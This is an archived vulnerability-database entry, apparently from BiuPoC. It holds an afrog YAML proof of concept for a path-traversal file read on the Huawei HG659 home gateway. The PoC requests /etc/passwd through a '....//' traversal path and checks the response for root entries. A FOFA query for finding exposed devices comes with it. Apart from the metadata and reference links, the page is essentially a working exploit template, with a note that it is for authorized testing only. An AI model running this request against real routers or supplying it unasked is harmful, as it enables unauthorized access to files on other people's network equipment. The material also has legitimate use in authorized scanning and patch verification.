---
title: 'huawei-home-gateway-hg659-fileread: Huawei Home Gateway Hg659 Fileread'
cve: ''
severity: 高危
type: ''
vendor: 华为
product: Huawei Home Gateway Hg659
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huawei-home-gateway-hg659-fileread.yaml
biupoc_url: https://poc.biu.life/ti/8X_07jC3kzIQ6Vef6fFLtSqQ3x7o3ku9wi0G7sNSiE3oQ1i7Lctp3Eu826bDWFX6QKRlOtV4g-zoGCNVXYiNFddpG6wLZkg7w5iMBJm2OQ
references:
- https://github.com/emadshanab/goby-poc/blob/main/Huawei-home-gateway-HG659-fileread.json
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+69
- https://cve.imfht.com/poc_detail/bcf4f7a9c7fa2d4f69cd0ed21009f991d9458b24
- https://github.com/cqr-cryeye-forks/goby-pocs
- https://www.ddosi.org/afrog/
- https://github.com/emadshanab/Goby_POC10
- https://vulners.com/cnvd/CNVD-2021-51861
- https://www.huawei.com/en/psirt/security-advisories/2019/huawei-sa-20191113-01-homerouter-en
---

# huawei-home-gateway-hg659-fileread: Huawei Home Gateway Hg659 Fileread

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8X_07jC3kzIQ6Vef6fFLtSqQ3x7o3ku9wi0G7sNSiE3oQ1i7Lctp3Eu826bDWFX6QKRlOtV4g-zoGCNVXYiNFddpG6wLZkg7w5iMBJm2OQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Huawei Home Gateway Hg659
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="HUAWEI-Home-Gateway-HG659"

## PoC

```yaml
id: huawei-home-gateway-hg659-fileread

info:
  name: Huawei Home Gateway Hg659 Fileread
  author: B1anda0
  severity: high
  description: |-
    fofa: app="HUAWEI-Home-Gateway-HG659"
  tags: huawei,hg659,fileread
  created: 2025/08/20

rules:
  r0:
    request:
      method: GET
      path: /lib///....//....//....//....//....//....//....//....//etc//passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_huawei-home-gateway-hg659-fileread-huawei-home-gateway-hg659-fileread.yaml`](../../pocs/2025/2025_huawei-home-gateway-hg659-fileread-huawei-home-gateway-hg659-fileread.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huawei-home-gateway-hg659-fileread.yaml
- https://github.com/emadshanab/goby-poc/blob/main/Huawei-home-gateway-HG659-fileread.json
- https://github.com/chaitin/xray/commits?after=aee9f9cecc3d49a1842a33c38b96af35a7d90168+69
- https://cve.imfht.com/poc_detail/bcf4f7a9c7fa2d4f69cd0ed21009f991d9458b24
- https://github.com/cqr-cryeye-forks/goby-pocs
- https://www.ddosi.org/afrog/
- https://github.com/emadshanab/Goby_POC10
- https://vulners.com/cnvd/CNVD-2021-51861
- https://www.huawei.com/en/psirt/security-advisories/2019/huawei-sa-20191113-01-homerouter-en
